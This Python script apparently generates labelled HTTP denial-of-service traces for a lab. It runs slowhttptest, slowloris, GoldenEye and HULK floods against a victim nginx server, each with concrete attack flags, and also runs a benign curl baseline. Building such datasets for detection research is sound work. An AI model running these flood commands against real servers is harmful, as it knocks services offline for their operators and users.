#!/usr/bin/env python3
"""HTTP DoS lab generator: real slowhttptest and slowloris.pl, GoldenEye (py3), and a source-faithful
HULK py3 port, against an nginx victim. One MODE per trace; bounded by timeout; exits 0."""
import os, sys, time, subprocess
V=os.environ.get("VICTIM_IP","203.0.113.18"); U="http://%s/"%V
MODE=sys.argv[1] if len(sys.argv)>1 else "slowhttptest"
def sh(c): print("+ "+c,flush=True); return subprocess.call(c,shell=True)
time.sleep(2)
if MODE=="slowhttptest":
    # T1499.002 low-rate HTTP request attack: slow headers (-H). Sends Referer: TESTING_PURPOSES_ONLY.
    sh("timeout 12 slowhttptest -c 200 -H -i 10 -r 100 -t GET -u %s -x 24 -p 3 -l 10 -g -o /tmp/sht || true"%U)
elif MODE=="slowloris":
    # T1499.002 partial HTTP request attack: slowloris.pl keeps partial headers open (MSIE UA, X-a: b)
    sh("timeout 12 perl /opt/tools/slowloris.pl -dns %s -port 80 -timeout 3 -num 150 || true"%V)
elif MODE=="goldeneye":
    # T1499.003 application exhaustion: GoldenEye randomized GET/POST flood
    sh("timeout 10 python3 /opt/tools/goldeneye.py %s -w 3 -s 10 -m get || true"%U)
elif MODE=="hulk":
    # T1499.003 application exhaustion: HULK randomized GET flood (source-faithful py3 port)
    sh("python3 /opt/tools/hulk3.py %s || true"%U)
elif MODE=="benign":
    for i in range(5):
        sh("curl -s -A 'Mozilla/5.0 (X11; Linux x86_64) Firefox/120.0' -H 'Accept: text/html' %s >/dev/null || true"%U)
sys.exit(0)
